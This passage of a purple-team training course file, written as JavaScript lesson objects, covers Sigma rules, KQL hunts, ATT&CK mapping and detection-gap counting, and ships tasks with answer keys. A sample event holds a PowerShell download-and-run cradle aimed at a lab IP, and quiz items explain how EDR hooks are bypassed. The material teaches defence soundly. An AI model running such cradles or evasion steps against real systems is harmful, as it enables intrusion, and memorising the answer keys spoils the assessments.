Which sensor/data-source pair covers this technique with FULL coverage? Reply with the sensor keyword and the one-word data-source keyword as a single lowercase hyphenated token.`,
          format: "one lowercase token: sensor keyword, hyphen, data-source keyword.",
          example: "if the full pair were the classic logon channel you would reply security-logon",
        },
        answer: {
          type: "input",
          accepted: ["sysmon-process"],
          explain:
            "Process creation is the only full cell: even a memory-only dump tool must run as a process, so the endpoint sensor's process event — the Sysmon-class driver's always-on collection — catches every execution regardless of tradecraft. The pair joins that sensor keyword to the process keyword.",
        },
        hints: [
          "Full beats partial — strike every cell that is partial, since memory-only tradecraft never touches it.",
          "Exactly one cell reads full; name its data source.",
          "Look up which sensor in the taught inventory emits that source, then join sensor keyword and source keyword with a hyphen.",
        ],
        guidewalk: [
          "Scan the coverage column for the single full cell.",
          "Read the data source named by that cell.",
          "Find the emitting sensor in the taught inventory.",
          "Reply sensor-keyword hyphen source-keyword, lowercase.",
        ],
        xp: 150,
        minutes: 45,
      },
    ],
    assessment: {
      title: "PUR-502 Certification Check",
      questions: [
        {
          q: "Which telemetry component keeps emitting script-block events after the EDR agent is completely uninstalled?",
          options: [
            "the agent's userland hooks",
            "the OS-native tracing providers behind the operational channels",
            "the sensor driver's kernel callbacks",
            "the EDR's cloud analytics",
          ],
        },
        {
          q: "Direct syscalls primarily blind which layer?",
          options: ["the kernel driver", "the audit policy", "userland API hooks inside ntdll", "the DNS query log"],
        },
        {
          q: "Restoring a pristine ntdll.dll into every process removes…",
          options: ["the EDR's userland inline hooks", "kernel process notifications", "script-block logging", "perimeter netflow"],
        },
        {
          q: "In a coverage matrix, a blind spot is a technique row with…",
          options: ["at least one partial cell", "no covered data-source cell at all", "exactly one full cell", "full coverage everywhere"],
        },
        {
          q: "Running a signed built-in binary mostly evades which detection style, while behavioral telemetry still records the run?",
          options: ["hash and signature reputation rules", "parent-child behavioral rules", "beaconing periodicity rules", "rare-process stacks"],
        },
      ],
      answers: [
        { idx: 1, why: "Providers belong to the OS, not the agent — script-block and process tracing keep flowing with the agent removed." },
        { idx: 2, why: "Direct syscalls skip the exported ntdll functions where the inline hooks live; the kernel layer still sees the results." },
        { idx: 0, why: "Pristine DLL bytes replace the inline patches the EDR placed in ntdll's API stubs — that layer only." },
        { idx: 1, why: "A blind spot is the absence: a technique with no covered cell in any column of the verified ingestion matrix." },
        { idx: 0, why: "Signed, trusted binaries defeat hash/reputation matching, but process telemetry records the execution anyway." },
      ],
      passScore: 4,
      xp: 150,
    },
  },
  {
    slug: "PUR-503",
    code: "PUR-503",
    title: "Sigma, KQL & Hunting Queries",
    level: "medium",
    summary:
      "Write detections the industry shares: Sigma rule anatomy and conversion, KQL hunting verbs over process telemetry, hypothesis-driven stack hunts for rare behavior — and the capstone discipline of tracing a rule against one event by hand.",
    hours: 5,
    lessons: [
      {
        id: "PUR-503-L1",
        idx: 1,
        title: "Sigma Rules: Anatomy of a Detection",
        brief: "Read and write Sigma rules — the portable, vendor-neutral detection format.",
        theory: [
          {
            type: "p",
            text: "Sigma is the open, vendor-neutral detection format: one YAML rule describes one pattern, and converters (pySigma and its backends) compile it to Splunk SPL, Elasticsearch EQL, Microsoft Sentinel KQL and more. Writing detections once in Sigma is how a purple team's findings outlive any single SIEM — the artifact a red run leaves behind is portable forever, and the repo's rule count is a coverage metric anyone can query.",
          },
          {
            type: "code",
            lang: "yaml",
            caption: "a complete worked rule, commented by its shape",
            code: `title: Suspicious Encoded PowerShell Command Line
id: e170f1d2-13da-4f66-b91f-a4b0e9e1c1a1
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    CommandLine|contains|all:
      - 'FromBase64String'
      - 'DownloadString'
  filter_editor:
    ParentImage|endswith: '\\Code.exe'
  condition: 'selection and not filter_editor'
falsepositives:
  - the lab's script editor invoking download helpers
level: high`,
          },
          {
            type: "table",
            head: ["Top-level key", "What it carries"],
            rows: [
              ["title", "the human name the queue displays"],
              ["id", "a stable UUID for referencing and de-duplication"],
              ["status", "lifecycle: experimental, test, stable"],
              ["logsource", "where the rule runs: product, service, category"],
              ["detection", "the matching logic: named selections and the boolean that combines them"],
              ["falsepositives", "known-benign context written for the analyst"],
              ["level", "the triage weight, low through critical"],
            ],
          },
          {
            type: "p",
            text: "Inside the detection block, a **selection** is a named set of field matchers; a **filter** is a selection whose job is exclusion. Modifiers refine matching: |contains is substring, |startswith and |endswith anchor the value's edges, |all forces every list value to match, and wildcards cover glob-style fields. The condition combines names with and, or, not and the '1 of' / 'all of' shorthands — the whole grammar fits on one page, which is the point: a rule you can read aloud is a rule a stranger can maintain.",
          },
          {
            type: "p",
            text: "The logsource decides where a rule evaluates: product windows plus category process_creation runs over process telemetry; service powershell runs over the script-block channel. A perfect selection evaluated against the wrong logsource is the most common reason a 'correct' rule never fires — read the logsource before the selection, every time.",
          },
          {
            type: "callout",
            tone: "info",
            title: "Where the boolean lives",
            text: "The matching logic lives in one place: the detection block holds the named selections, and the boolean field inside that same block states how they combine. Every converter reads both from there — a rule is its detection block plus the metadata around it.",
          },
        ],
        task: {
          prompt: `A rule exactly as committed to the lab's Sigma repo:

title: Rare office-spawned interpreter
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage|endswith: '\\winword.exe'
    Image|endswith: '\\powershell.exe'
  condition: selection

Name the top-level block that carries the matching logic, together with the field inside it that holds the boolean expression. Reply both keywords as one lowercase hyphenated token, block name first.`,
          format: "one lowercase token: block keyword, hyphen, field keyword.",
          example: "if asked for the placement keys you would reply logsource-product",
        },
        answer: {
          type: "input",
          accepted: ["detection-condition"],
          explain:
            "Sigma keeps all matching logic in one place: the detection block holds the named selections, and the boolean field inside that same block states how they combine. In the committed rule, the selection is nested under the block and the boolean sits as its sibling field — both keywords joined are the reply.",
        },
        hints: [
          "The rule has several top-level keys, but only one block contains the boolean expression.",
          "Check the indentation: the boolean sits nested INSIDE the block that owns the selections, not beside it at top level.",
          "Reply the owning block's keyword and the boolean field's keyword, hyphenated, block first, lowercase.",
        ],
        guidewalk: [
          "List the rule's top-level keys and find which one contains the selection.",
          "Confirm the boolean field's indentation — it lives inside that same block.",
          "Join the block keyword and the boolean field keyword with a hyphen, lowercase.",
        ],
        xp: 100,
        minutes: 25,
      },
      {
        id: "PUR-503-L2",
        idx: 2,
        title: "KQL for Hunters: where, project, summarize",
        brief: "Read and trace KQL pipe stages over the DeviceProcessEvents schema.",
        theory: [
          {
            type: "p",
            text: "KQL is the pipe language over Microsoft's advanced-hunting schemas: each stage takes the row set from the previous stage and transforms it. DeviceProcessEvents — the Defender for Endpoint process table — is the one every hunter lives in: one row per process start, carrying Timestamp, DeviceName, FileName, ProcessCommandLine and the account context. A query is read top to bottom like a sentence: table, filter, filter, shape.",
          },
          {
            type: "code",
            lang: "kql",
            caption: "the shape of almost every first hunt",
            code: `DeviceProcessEvents
| where Timestamp > ago(1d)
| where FileName =~ "powershell.exe"
| where ProcessCommandLine has_any ("-enc", "-EncodedCommand")
| project Timestamp, DeviceName, ProcessCommandLine`,
          },
          {
            type: "table",
            head: ["Verb", "What it does", "Typical use"],
            rows: [
              ["where", "filters rows by a predicate", "cut noise before anything expensive"],
              ["project", "selects the columns carried forward", "trim the row for the analyst"],
              ["summarize", "groups rows and computes aggregates", "count() by a key — the stack-building verb"],
              ["extend", "computes new columns", "extract flags and names from strings"],
            ],
          },
          {
            type: "p",
            text: "Order is cost control: filter first, aggregate second, project last — the pipe discards rows at the cheapest stage. summarize count() by FileName turns a million-row day into a stack of counts per binary, which is precisely the substrate for the next lesson's hunting patterns. The same discipline applies to any hunting platform that pipes: filter early, shape late.",
          },
          {
            type: "p",
            text: "Match operators decide what a hunt sees: =~ is case-insensitive equality; has_any is true when any listed token appears; has matches whole terms faster than contains. For command lines these distinctions are detection properties, not style choices — a filter that misses '-ENCODEDCOMMAND' because of case handling is a coverage hole wearing a query's clothes.",
          },
          {
            type: "callout",
            tone: "info",
            title: "A query is a detection in waiting",
            text: "Every hunting query that proves its hypothesis graduates into a rule — in this platform, exported to Sigma for the repo. The hunt finds the pattern; the rule watches the full stream forever after.",
          },
        ],
        task: {
          prompt: `Advanced-hunting excerpt — six rows of DeviceProcessEvents — and the query the analyst ran against it:

DeviceProcessEvents
| where FileName =~ "powershell.exe"
| where ProcessCommandLine has_any ("-enc", "-EncodedCommand")
| project Timestamp, DeviceName, ProcessCommandLine

| Timestamp | DeviceName | FileName | ProcessCommandLine |
| 2025-01-07T09:41Z | trainlab-ws-11 | powershell.exe | powershell.exe -EncodedCommand SQBFAF... |
| 2025-01-07T09:48Z | trainlab-ws-07 | cmd.exe | cmd.exe /c whoami |
| 2025-01-07T10:07Z | trainlab-ws-11 | powershell.exe | powershell.exe -enc aGVsbG8 |
| 2025-01-07T10:19Z | trainlab-ws-08 | powershell.exe | powershell.exe -NoProfile -Command Get-Process |
| 2025-01-07T10:41Z | trainlab-ws-40 | winword.exe | winword.exe /macroview invoice.docm |
| 2025-01-07T11:08Z | trainlab-ws-45 | powershell.exe | powershell.exe -EncodedCommand SQBFAF... |

How many rows does the query return over this excerpt?`,
          format: "a single integer.",
          example: "if the excerpt yielded five surviving rows you would reply 5",
        },
        answer: {
          type: "input",
          accepted: ["3"],
          explain:
            "Only the first, third and sixth rows survive both filters: they alone are powershell.exe (case-insensitive equality) AND carry an encoding flag in the command line. The cmd.exe and winword.exe rows die at the first filter; the Get-Process invocation dies at the second because its flags never include an encoding token.",
        },
        hints: [
          "Run the filters in pipe order: the file-name equality test first, then the command-line flag test.",
          "Rows from other binaries drop at the first filter; the plain Get-Process run drops at the second.",
          "Count what survives — interpreter starts that carry either encoding flag.",
        ],
        guidewalk: [
          "Keep only rows whose FileName equals the interpreter, case-insensitively.",
          "Of those, keep rows whose command line carries either encoding flag.",
          "Count the rows still standing.",
        ],
        xp: 110,
        minutes: 30,
      },
      {
        id: "PUR-503-L3",
        idx: 3,
        title: "Hypothesis-Driven Hunting: Stack and Rare-Process",
        brief: "Turn a falsifiable hypothesis into a stack query and a rare-pair candidate.",
        theory: [
          {
            type: "p",
            text: "Hunting is hypothesis-driven or it is noise-generation. A hunt starts from a falsifiable sentence — 'if an adversary ran macros in documents this week, office binaries would appear as parents of interpreters' — and the query either finds evidence or proves absence; both outcomes feed detection engineering. The hypothesis decides the schema, the key and the rarity threshold before a single row is read.",
          },
          {
            type: "p",
            text: "**Stack hunting** is the core technique: aggregate the table by a key, then read the tails. Counting executions per binary, per parent-child pair or per command-line shape collapses a week of telemetry into a few hundred stack rows; the interesting values sit at both ends — the one-off that should never exist, and the suspicious volume that grew overnight.",
          },
          {
            type: "code",
            lang: "kql",
            caption: "stacking parent-child pairs and reading the rare tail",
            code: `DeviceProcessEvents
| summarize Count = count() by ParentImage, Image
| where Count <= 5
| sort by Count asc`,
          },
          {
            type: "table",
            head: ["Pair", "Count", "Reading"],
            rows: [
              ["explorer.exe to powershell.exe", "410", "normal user activity — the noise floor"],
              ["cmd.exe to powershell.exe", "118", "script wrappers — normal"],
              ["winword.exe to powershell.exe", "1", "macro firing — the hunt hit"],
              ["winword.exe to winword.exe", "9", "self-spawn, benign"],
            ],
          },
          {
            type: "p",
            text: "**Rare-process hunting** is stack hunting with a baseline: a pair or binary is rare because its historical count is near zero. Office-to-interpreter pairs are the classic — explorer parents hundreds of shells a day, but a word processor parenting one is a macro firing. Rarity alone is never a verdict: legitimate admin tooling is rare too, so the hunt produces candidates for enrichment, not conclusions.",
          },
          {
            type: "callout",
            tone: "warn",
            title: "Enrich before escalating",
            text: "A hunt hit without asset, user and change-ticket context is a guess — and guesses burn analyst trust faster than they burn intrusions. The hunt stops at candidates; enrichment is the next stage's job.",
          },
        ],
        task: {
          prompt: `One week of process telemetry from the trainlab.example lab, stacked by parent-child pair:

| Parent | Child | Count |
| explorer.exe | powershell.exe | 410 |
| cmd.exe | powershell.exe | 118 |
| winword.exe | powershell.exe | 1 |
| winword.exe | winword.exe | 9 |
| trainlab-mgr.exe | powershell.exe | 77 |

The hunt hypothesis: macro execution — an office application spawning an interpreter. Work the stack with the taught method: isolate the rare tail (fewer than five executions), then pick the pair in that tail which also fits the hypothesis. Reply with the anomalous child process name and its parent process name — lowercase, extensions dropped, child first, joined by a hyphen.`,
          format: "one lowercase token: child, hyphen, parent — extensions dropped.",
          example: "if the anomaly were cmd.exe under firefox.exe you would reply cmd-firefox",
        },
        answer: {
          type: "input",
          accepted: ["powershell-winword"],
          explain:
            "Two pairs sit in the rare tail — winword.exe to powershell.exe at one execution, and winword.exe to itself at nine. The hypothesis disambiguates: an office binary spawning an interpreter matches the first pair only; the self-spawn has no interpreter child. The child is powershell under the parent winword.",
        },
        hints: [
          "Apply the rarity floor to the stack first — which pairs fall under five executions?",
          "The rare tail holds a self-pair and an interpreter pair; the hypothesis is the tie-breaker.",
          "An office parent with an interpreter child is the macro pattern — reply child first, then parent.",
        ],
        guidewalk: [
          "Mark every pair below the rarity floor of five or fewer executions.",
          "Test each rare pair against the hypothesis: office parent, interpreter child.",
          "Drop the self-pair — no interpreter there.",
          "Reply child name, hyphen, parent name, lowercase, extensions stripped.",
        ],
        xp: 120,
        minutes: 30,
      },
      {
        id: "PUR-503-L4",
        idx: 4,
        title: "Capstone: Does the Rule Fire?",
        brief: "Trace a Sigma rule against one synthetic event, clause by clause, to its verdict.",
        theory: [
          {
            type: "p",
            text: "The last mile of detection work is done by hand: given one rule and one event, decide whether the alert exists. Every named clause is evaluated separately, then the boolean is applied — and the order matters, because filters are negated guards whose match REMOVES the alert. Engineers who skip the separate evaluation merge selection and filter logic in their heads and verdict wrong.",
          },
          {
            type: "table",
            head: ["Step", "Question", "Failure mode"],
            rows: [
              ["evaluate the selection", "does the event satisfy the field matchers?", "a partial match counts as no match"],
              ["evaluate the filter", "does the event fall in the known-benign set?", "forgetting that a matched filter suppresses"],
              ["apply the boolean", "combine clause results exactly as written", "reading 'not' as an afterthought"],
            ],
          },
          {
            type: "code",
            lang: "text",
            caption: "a worked trace, different rule",
            code: `rule:    selection: EventID 4104 + ScriptBlockText|contains 'DownloadString'
         filter_maint: User|endswith 'svc-backup'
         condition:   selection and not filter_maint
event:   EventID 4104, ScriptBlockText '…DownloadString…', User TRAINLAB\\j.riley
trace:   selection -> hit    filter -> miss
verdict: condition true -> alert queued`,
          },
          {
            type: "p",
            text: "Filter semantics are where verdicts go to die: in 'selection and not filter', the filter exists to remove matches that are known-benign. A filter that MATCHES means the event is suppressed; a filter that misses means the selection stands. The condition is false exactly when the negated clause evaluates true — a perfect selection match can still produce silence, and that silence is correct behavior, not a rule bug.",
          },
          {
            type: "callout",
            tone: "warn",
            title: "The exam trap is the production trap",
            text: "A perfect selection match that dies in the filter. Trace the negation before verdicting — half of all 'rule does not fire' escalations are working rules with matched filters doing exactly what they were written to do.",
          },
          {
            type: "p",
            text: "Modifiers recap for the trace: |contains is substring; |endswith anchors to the tail of the value; a list of values under one field is OR by default unless |all forces every value to match. Case handling depends on the backend, but in this lab's pipeline string matchers are case-insensitive — matching the way most SIEM backends behave.",
          },
        ],
        task: {
          prompt: `Rule from the lab's Sigma repo, and the day's event from the script-block channel, exactly as ingested:

title: Encoded download cradle via script block
logsource:
  product: windows
  service: powershell
detection:
  selection:
    EventID: 4104
    ScriptBlockText|contains:
      - 'FromBase64String'
      - 'DownloadString'
  filter_backup:
    User|endswith: 'svc-backup'
  condition: 'selection and not filter_backup'

Event:
{
  "EventID": 4104,
  "ScriptBlockText": "IEX (New-Object Net.WebClient).DownloadString('http://10.10.10.99/a.ps1')",
  "User": "TRAINLAB\\svc-backup"
}

The alert never appeared in the SOC queue. Reply with the clause responsible for the missing alert — the clause whose own match made the negated guard evaluate true — as its keyword joined by a hyphen to the word hit.`,
          format: "clause keyword, hyphen, hit or miss — describing that clause's own evaluation.",
          example: "if a failed selection were to blame you would reply selection-miss",
        },
        answer: {
          type: "input",
          accepted: ["filter-hit"],
          explain:
            "The event satisfies the selection — the script-block event with DownloadString in the text — but its User ends in svc-backup, so the filter matched too. Under 'selection and not filter_backup', the matched negated clause makes the whole condition false: no alert is queued. The responsible clause is the filter, and it hit.",
        },
        hints: [
          "Evaluate each named clause separately against the event before touching the boolean — both of them DO match here.",
          "Filters are negated guards: their match suppresses the alert even on a perfect selection match.",
          "Find the clause whose match, run through the negation, made the whole condition evaluate false — name it with its own verdict.",
        ],
        guidewalk: [
          "Evaluate the selection field by field against the event.",
          "Evaluate the filter clause the same way.",
          "Combine per the condition string, honoring the negation.",
          "Name the clause whose match flipped the outcome, and report its own result as hit or miss.",
        ],
        xp: 130,
        minutes: 40,
      },
    ],
    assessment: {
      title: "PUR-503 Certification Check",
      questions: [
        {
          q: "In a Sigma rule, the boolean condition is placed…",
          options: [
            "as a top-level sibling of logsource",
            "inside the detection block together with the selections",
            "inside the logsource block",
            "in the falsepositives list",
          ],
        },
        {
          q: "The modifier ScriptBlockText|contains requires the field to…",
          options: ["equal the value exactly", "start with the value", "match a case-sensitive regex", "contain the value as a substring"],
        },
        {
          q: "summarize count() by FileName in KQL produces…",
          options: ["one row per file name with its event count", "a projection of columns", "a row filter", "a cross-join"],
        },
        {
          q: "Stack hunting surfaces candidates by…",
          options: ["manually reading every row", "raising all severities to high", "counting events per key and inspecting the rare tail", "exporting to a spreadsheet"],
        },
        {
          q: "A Sigma filter clause exists to…",
          options: ["make the rule fire more often", "suppress events that fall into a known-benign set", "rename fields across backends", "declare the log channel"],
        },
      ],
      answers: [
        { idx: 1, why: "The detection block owns the selections and the boolean alike — one block carries all matching logic." },
        { idx: 3, why: "|contains is a substring match; equality, prefix and regex are the other modifiers' jobs." },
        { idx: 0, why: "summarize groups by the key and computes the aggregate — the stack that hunting reads." },
        { idx: 2, why: "Stacking collapses telemetry into counts per key; the rare tail is where the candidates live." },
        { idx: 1, why: "Filters are negated guards: a matched filter removes known-benign events the selection would otherwise catch." },
      ],
      passScore: 4,
      xp: 150,
    },
  },
  {
    slug: "PUR-504",
    code: "PUR-504",
    title: "Red-Blue Feedback: ATT&CK & Purple Teaming",
    level: "medium",
    summary:
      "Close the loop between red and blue: map TTPs to ATT&CK data sources, run attack-detect-tune-rerun rounds until the detections hold, rehearse atomics safely, and count the detection gaps that survive the engagement.",
    hours: 4,
    lessons: [
      {
        id: "PUR-504-L1",
        idx: 1,
        title: "The ATT&CK Mapping Workflow",
        brief: "Turn a planned TTP into its technique-to-data-source mapping artifact.",
        theory: [
          {
            type: "p",
            text: "Purple teams need a shared language, and ATT&CK is it: tactics give the why, techniques give the how, and — the part purple work actually leans on — **data sources** name the telemetry that can observe each technique. The mapping workflow is a fixed order: pick the technique from the threat model, read off its data sources, intersect with what the SOC genuinely collects, write the detection, and label the rule with the technique ID so coverage reporting is a query instead of a meeting.",
          },
          {
            type: "table",
            head: ["Technique", "Primary data source", "Typical detection"],
            rows: [
              ["T1059.001 encoded PowerShell", "script execution", "script-block rules on encoding flags and download cradles"],
              ["T1547.003 service persistence", "process and service events", "a new service whose binary lives outside Program Files"],
              ["T1110 password spray", "logon session", "failure bursts per account and per source host"],
              ["T1003.001 LSASS dump", "process access", "handle requests against LSASS from unusual parents"],
            ],
          },
          {
            type: "p",
            text: "The technique-to-source mapping is the first artifact of every purple round, written before any payload runs: it predicts what should fire, which is the only way to recognize what failed to fire. A round without the mapping produces anecdotes; a round with it produces a scoreboard. When the SOC's inventory lacks the mapped source, that is a finding on its own — the round just proved a collection gap, and no rule can patch it.",
          },
          {
            type: "list",
            items: [
              "choose the technique from the threat model, not from the toolkit",
              "read the technique's data sources from the matrix",
              "intersect those sources with the SOC's verified ingestion",
              "write or verify the detection against the full source",
              "label the rule with the technique ID for coverage queries",
            ],
          },
          {
            type: "callout",
            tone: "info",
            title: "Composite convention",
            text: "The mapping artifact in this path is one token: technique ID and the one-word data-source keyword, hyphen-joined. The same composite style every later lesson grades on — unambiguous, greppable, and impossible to mistake for prose.",
          },
        ],
        task: {
          prompt: `Planning the next lab round on the 10.10.10.0/24 subnet. The red team will run a password spray (T1110) against trainlab.example accounts: rapid authentication attempts across many usernames from a single host. The SOC's verified ingestion inventory: process creation with command lines, PowerShell script blocks, service installs, file creates, DNS queries, and the classic logon events forwarded from every domain controller. Apply the taught workflow and write the round's mapping artifact for this technique: reply with the technique ID and the one-word primary data-source keyword as one lowercase hyphenated token — the source the spray lights up on the domain controllers.`,
          format: "one lowercase token: technique ID, hyphen, data-source keyword.",
          example: "if the round planned PowerShell execution you would reply t1059-script",
        },
        answer: {
          type: "input",
          accepted: ["t1110-logon"],
          explain:
            "A password spray is T1110, and its primary observable is the flood of authentication attempts — which lands in logon-session telemetry on the domain controllers, the one inventory item that sees every attempt. The mapping artifact pairs the technique ID with the logon keyword.",
        },
        hints: [
          "Classify the plan first — the theory's mapping table names the technique for rapid auth attempts across accounts.",
          "Read that technique's primary data source: what telemetry does a flood of failed authentications light up?",
          "Join the technique ID to the one-word source keyword with a hyphen, lowercase.",
        ],
        guidewalk: [
          "Identify the technique from the plan description, using the taught mapping table.",
          "Look up the primary data source for that technique.",
          "Confirm the SOC's inventory actually collects it — the domain controllers forward it.",
          "Reply technique-ID hyphen source-keyword, lowercase.",
        ],
        xp: 90,
        minutes: 20,
      },
      {
        id: "PUR-504-L2",
        idx: 2,
        title: "The Purple Loop: Attack, Detect, Tune, Rerun",
        brief: "Run the four-stage loop and read a round log to find where it stands.",
        theory: [
          {
            type: "p",
            text: "The purple loop is the engagement's heartbeat: **attack**, **detect**, **tune**, **rerun**. The red side executes one TTP; the blue side records exactly what fired and what missed; the tuning stage fixes the misses — a rule written, a collection enabled, a threshold changed; and the rerun proves the fix against the same TTP on the same host. Then the loop takes the next technique. One loop per technique, no skipping stages, ever.",
          },
          {
            type: "table",
            head: ["Stage", "What happened (worked round)", "Output"],
            rows: [
              ["attack", "encoded PowerShell stager executed on host 10.10.10.5", "T1059.001 executed"],
              ["detect", "process alert fired; script-block rule missed — channel off on that host", "one hit, one miss"],
              ["tune", "enable script-block collection on the host; add the stager's flag to the rule", "change ticket merged"],
              ["rerun", "same stager, same host, same window", "both detections now alert"],
            ],
          },
          {
            type: "p",
            text: "The loop is a controlled experiment only because nothing else changes between detect and rerun: same TTP, same host, same time window. Skip the rerun and the tuned detection is a hypothesis; skip the tune and the miss is a documented failure nobody is responsible for. The stage names matter because the platform logs them — a round log is a sequence of stage rows, and reading one is how both teams know exactly where the loop currently stands.",
          },
          {
            type: "callout",
            tone: "info",
            title: "The rerun is the proof of work",
            text: "A tuned detection that has not been re-run against the original TTP is not coverage — it is a promise with a timestamp. Zero-gap engagements are the purple program's grade, and the rerun is where the grade is earned.",
          },
          {
            type: "list",
            items: [
              "the execution log: what the red side ran, where, when",
              "the scoreboard: which detections fired, which missed",
              "the tuning changelog: every rule or collection change, with its owner",
              "the rerun result: the same TTP, detected",
            ],
          },
        ],
        task: {
          prompt: `Round log from the lab's purple platform — the first round of the credential-dumping TTP:

| Stage | Status |
| attack | done — in-memory dump executed on host 10.10.10.7 |
| detect | done — process alert fired; LSASS-access alert missed |
| ??? | ??? |
| ??? | ??? |

Per the taught loop, fill the two masked stages in order. Reply with both stage names, lowercase, joined by a single hyphen.`,
          format: "the two stage names in taught order, lowercase, hyphen-joined.",
          example: "if the masked stages were the loop's first pair you would reply attack-detect",
        },
        answer: {
          type: "input",
          accepted: ["tune-rerun"],
          explain:
            "The taught loop runs attack, then detect, then tune, then rerun. The round's first pair is complete, so the masked stages are tune followed by rerun: write the missing LSASS-access alert, then replay the same dump on the same host to prove it fires.",
        },
        hints: [
          "Write the four taught stages in order before reading the round log.",
          "The completed pair in the log tells you where the loop currently stands.",
          "The masked cells are the loop's remaining tail — name both stages in order and join them with a hyphen.",
        ],
        guidewalk: [
          "Recall the taught loop's stage order.",
          "Locate the completed stages in the round log.",
          "The unfinished tail of the sequence fills the masked cells.",
          "Join those two stage names with a hyphen, lowercase.",
        ],
        xp: 100,
        minutes: 25,
      },
      {
        id: "PUR-504-L3",
        idx: 3,
        title: "Atomic Testing: Safe Rehearsal of TTPs",
        brief: "Classify atomic tests by side-effect class and apply the rehearsal approval rules.",
        theory: [
          {
            type: "p",
            text: "An atomic test is the smallest safe unit of a TTP: one technique, one host, one observable, executed deliberately with its side effects written down before the run. Atomics are how a purple team rehearses — a full intrusion chain has too many variables to attribute a miss; an atomic has exactly one, so a missed detection has exactly one owner. Rehearsed atomics are also how detections get validated before a full round wastes them.",
          },
          {
            type: "table",
            head: ["Class", "Definition", "Rehearsal rule"],
            rows: [
              ["volatile", "memory-only, self-cleaning, nothing persists", "auto-approved for lab windows — run first"],
              ["disk-writing", "creates files that must be removed", "staging hosts only — run second"],
              ["persistence-simulating", "leaves an artifact a real clean-up must remove", "change ticket plus canary host — run last"],
              ["production-impacting", "touches data or availability", "never in rehearsal — simulate instead"],
            ],
          },
          {
            type: "p",
            text: "The rehearsal rules that keep atomics safe: label every card with its side-effect class before the window opens; run inside the lab subnet only; clean up, then VERIFY the cleanup with a collection query. An atomic that leaves artifacts poisons the next round's telemetry and the scoreboard after it — the platform does not distinguish your leftover service from the red team's persistence.",
          },
          {
            type: "callout",
            tone: "warn",
            title: "Cleanup is part of the test",
            text: "A leftover service or dump file will fire detections in the next round and muddy the scoreboard you are trying to keep clean. Verification of cleanup is a step, not an afterthought — and it is the step most programs skip.",
          },
          {
            type: "list",
            items: [
              "the technique ID and the exact command the atomic runs",
              "the side-effect class, declared before the run",
              "the expected telemetry and the detection that should fire",
              "the cleanup steps and the query that proves they worked",
            ],
          },
          {
            type: "p",
            text: "Approvals follow the class mechanically, which is what makes rehearsal scale: volatile atomics run in any lab window; disk-writing needs a staging host; persistence-simulating needs a ticket and a canary; production-impacting never runs at all. The approval question is answered by the card's class column, not by judgment at run time — judgment is where inconsistency and accidents live.",
          },
        ],
        task: {
          prompt: `Atomic cards queued for tomorrow's rehearsal window on the trainlab.example lab subnet:

| Technique | Simulates | Side effects |
| T1110 | password spray against lab-only test accounts | authentication failures only; nothing persists |
| T1003 | LSASS mini-dump of the operator's own process | writes a dump file to disk |
| T1547.003 | service install for persistence | leaves a service behind |
| T1046 | internal sweep of the lab subnet | network noise only; nothing persists |
| T1059.001 | encoded PowerShell launcher | drops a loader to disk |

Taught rule: an atomic is auto-approved for the window only if it is volatile — no disk writes and nothing left behind. Reply with the technique IDs of every auto-approved atomic, in table order, lowercase, joined by a single hyphen.`,
          format: "the auto-approved technique IDs, lowercase, in table order, hyphen-joined.",
          example: "if the approved set were the service install and the sweep you would reply t1547-t1046",
        },
        answer: {
          type: "input",
          accepted: ["t1110-t1046"],
          explain:
            "The spray and the sweep are the only volatile atomics: authentication failures and network noise persist nothing and write nothing to disk. The dump writes a file, the service install leaves a service, and the launcher drops a loader — all three need staging hosts or change tickets, so the auto-approved set is the spray and the sweep.",
        },
        hints: [
          "Apply the volatility test per row: any disk write or leftover artifact disqualifies the card.",
          "Failures and noise that persist nothing are the safe class — check which rows claim anything persistent.",
          "Two rows pass; join their technique IDs with a hyphen, lowercase, in table order.",
        ],
        guidewalk: [
          "Test each row: does it write to disk? does it leave anything behind?",
          "Strike every row that fails either question.",
          "Collect the surviving technique IDs in table order.",
          "Join them with a hyphen, lowercase.",
        ],
        xp: 110,
        minutes: 30,
      },
      {
        id: "PUR-504-L4",
        idx: 4,
        title: "Capstone: Count the Detection Gaps",
        brief: "Read an attack replay table and count the rows where the expected detection never came true.",
        theory: [
          {
            type: "p",
            text: "The engagement's last artifact is the **attack replay table**: every red action, the telemetry actually seen for it, and the detection that was expected. The gap count — the rows where the expected detection did not come true — is the number the next quarter of detection work is built from. Both failure modes count as gaps: telemetry that never arrived, and telemetry that arrived but no rule consumes.",
          },
          {
            type: "table",
            head: ["Action", "Telemetry seen", "Expected detection", "Verdict"],
            rows: [
              ["macro ran encoded PowerShell", "process and script events seen", "encoded-command rule fired", "covered"],
              ["new service installed for persistence", "service-install event seen", "new-service alert fired", "covered"],
              ["in-memory dump of LSASS", "nothing collected on that host", "access alert", "gap"],
            ],
          },
          {
            type: "p",
            text: "Counting discipline: a row is covered only when the expected detection actually happened in the window — a detection that exists in the repo but did not fire is still a gap. And a row with telemetry but no consuming rule is as much a gap as a row with no telemetry at all: the blue side saw the bytes and wasted them. The count answers 'how much'; the column-wise read answers 'where to spend the next change window'.",
          },
          {
            type: "callout",
            tone: "info",
            title: "The gap count drives the loop",
            text: "Every gap becomes a tune item with an owner, and the rerun of the same TTP closes the row. Zero-gap engagements are the purple program's grade — the number is small enough to quote in one line and blunt enough to be honest.",
          },
          {
            type: "list",
            items: [
              "one row per red action, written as it happened",
              "telemetry-seen filled from the collection platform, not from memory",
              "expected-detection filled from the round's mapping artifact",
              "the count of rows where expected did not happen, stated out loud",
            ],
          },
        ],
        task: {
          prompt: `Attack replay table from the final purple round on the trainlab.example lab subnet:

| Action | Telemetry seen | Expected detection |
| phishing document opened (T1566.001) | mail gateway logged and quarantined the attachment | gateway quarantine alert |
| encoded PowerShell stager executed (T1059.001) | process event with command line; script block captured | encoded-command rule fired |
| in-memory LSASS dump executed (T1003.001) | no process-access collection on that host | LSASS-access alert |
| persistence service installed (T1547.003) | service-install event in the System channel | new-service alert fired |
| archive staged via rar (T1560.001) | file-create event logged | staging rule — not yet written; nothing fired |
| implant beacon to 10.10.10.99 over TLS (T1071.001) | periodic connections visible in perimeter flow | beacon periodicity rule — written last round, fired |

Per the taught debrief method, count the actions whose expected detection did NOT come true — the remaining detection gaps. Reply with the integer.`,
          format: "a single integer.",
          example: "if the table showed four gap rows you would reply 4",
        },
        answer: {
          type: "input",
          accepted: ["2"],
          explain:
